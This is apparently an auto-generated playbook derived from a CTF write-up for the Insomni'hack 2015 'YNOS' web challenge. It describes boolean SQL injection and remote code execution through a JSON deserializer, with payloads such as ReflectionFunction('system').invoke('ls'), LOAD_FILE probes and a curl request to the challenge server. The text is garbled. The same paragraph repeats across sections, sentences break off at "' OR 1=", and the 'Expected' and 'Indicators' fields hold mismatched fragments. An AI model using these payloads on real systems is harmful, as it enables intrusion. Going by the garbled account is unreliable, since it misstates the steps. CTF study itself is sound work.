# Insomni’hack CTF Teaser 2015: YNOS

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-789C2B66BCE02852`
> Repository: ctfs/write-ups-2015
> Original path: insomni-hack-ctf-teaser-2015/ynos/README.md
> Source: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/insomni-hack-ctf-teaser-2015/ynos/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Insomni Hack CTF Teaser 2015
**Difficulty:** 

## Description

by ichung and mathiasbynens presents a login screen. Some random guesses reveal we can log in using the username admin with password admin. Now we can browse artists, films, and directors. Clicking any of those links triggers an Ajax request to /INSO.RPC with some JSON-formatted data:

## Concept

by ichung and mathiasbynens presents a login screen. Some random guesses reveal we can log in using the username admin with password admin. Now we can browse artists, films, and directors. Clicking any of those links triggers an Ajax request to /INSO.RPC with some JSON-formatted data:

## Objective

Reproduce the documented solution for Insomni’hack CTF Teaser 2015: YNOS and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- By team "curryboys" - Istvan Chung, Husayn Karimi, William Marshall
- By team "curryboys" - Istvan Chung, Husayn Karimi, William Marshall (command 2)
- By team "curryboys" - Istvan Chung, Husayn Karimi, William Marshall (command 3)

## Tools

curl, file

## Phases

### analysis: Write-up

by ichung and mathiasbynens presents a login screen. Some random guesses reveal we can log in using the username admin with password admin. Now we can browse artists, films, and directors. Clicking any of those links triggers an Ajax request to /INSO.RPC with some JSON-formatted data:

```bash
curl -H 'Content-Type: application/json' -H 'Accept: */*' -H 'Cache-Control: no-cache' -H 'X-Requested-With: XMLHttpRequest' -H 'Cookie: AWSELB=CFABFDBD1C5BB6C16340B9340EA064028E4DF570D44D64084C319E70EE8D963FBDB0FBB63151BAE16EB9FFA8E0D4123E34E5D7D9AA1E396E163C4F960FFBFF45E6083CB961; session=fe5e3eddfcad1992c22b98cfd8d3e5b3' --data-binary '{"c":{"name":"page"},"a":{"name":"render","params":{"name":"artists"}}}' 'http://ynos.teaser.insomnihack.ch/INSO.RPC'

Artists

  Jonny Lee Miller
  Angelina Jolie
  Jesse Bradford
  Matthew Lillard
  Laurence Mason
  Fisher Stevens
```

**Expected:** reveal we can log in using the username admin with password admin.

### analysis: By team "curryboys" - Istvan Chung, Husayn Karimi, William Marshall

This one boils down to a boolean SQL injection attack and a code execution from a custom PHP deserialization function. I noticed by using Firebug that the main login screen encodes the username and password as JSON in a POST request to /INSO.RPC on the server, in the format Although I didn't know it at the time, it turns out that this is in fact the serialized format of a class called user, requesting the action login, a function to be called with the given parameters. Placing the string ' OR 1=

Documented artifact:

**Expected:** {"c":{"name":"user"},"a":{"name":"login","params":"username|password"}}
...
{"c":{"name":"page"},"a":{"name":"render","params":"home"}}
...
LOAD_FILE('/path/to/file') IS NOT NULL
...
new ReflectionFunction("system").invoke("ls")
...
{"c":{"name":"ReflectionFunction", "params":"system"},
 "a":{"name":"invoke","params":"ls"}}

### analysis: By team "curryboys" - Istvan Chung, Husayn Karimi, William Marshall (command 2)

This one boils down to a boolean SQL injection attack and a code execution from a custom PHP deserialization function. I noticed by using Firebug that the main login screen encodes the username and password as JSON in a POST request to /INSO.RPC on the server, in the format Although I didn't know it at the time, it turns out that this is in fact the serialized format of a class called user, requesting the action login, a function to be called with the given parameters. Placing the string ' OR 1=

```text
INSO.RPC
___THE_FLAG_IS_IN_HERE___
___THE_FLAG_IS_IN_HERE___.save
artists.php
bootstrap.min.css
bootstrap.min.js
classes.php
directors.php
films.php
functions.php
home.php
index.php
jquery-2.1.1.min.js
login.php
logout.php
preload.php
```

**Expected:** {"c":{"name":"user"},"a":{"name":"login","params":"username|password"}}
...
{"c":{"name":"page"},"a":{"name":"render","params":"home"}}
...
LOAD_FILE('/path/to/file') IS NOT NULL
...
new ReflectionFunction("system").invoke("ls")
...
{"c":{"name":"ReflectionFunction", "params":"system"},
 "a":{"name":"invoke","params":"ls"}}

### analysis: By team "curryboys" - Istvan Chung, Husayn Karimi, William Marshall (command 3)

This one boils down to a boolean SQL injection attack and a code execution from a custom PHP deserialization function. I noticed by using Firebug that the main login screen encodes the username and password as JSON in a POST request to /INSO.RPC on the server, in the format Although I didn't know it at the time, it turns out that this is in fact the serialized format of a class called user, requesting the action login, a function to be called with the given parameters. Placing the string ' OR 1=

Documented artifact:
<REDACTED_FLAG>

**Expected:** {"c":{"name":"user"},"a":{"name":"login","params":"username|password"}}
...
{"c":{"name":"page"},"a":{"name":"render","params":"home"}}
...
LOAD_FILE('/path/to/file') IS NOT NULL
...
new ReflectionFunction("system").invoke("ls")
...
{"c":{"name":"ReflectionFunction", "params":"system"},
 "a":{"name":"invoke","params":"ls"}}

## Source

- Repository: `ctfs/write-ups-2015`
- Path: `insomni-hack-ctf-teaser-2015/ynos/README.md`
- Commit: `172d7cf5cfc238804e127e299868365bec1c19ee`
- URL: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/insomni-hack-ctf-teaser-2015/ynos/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
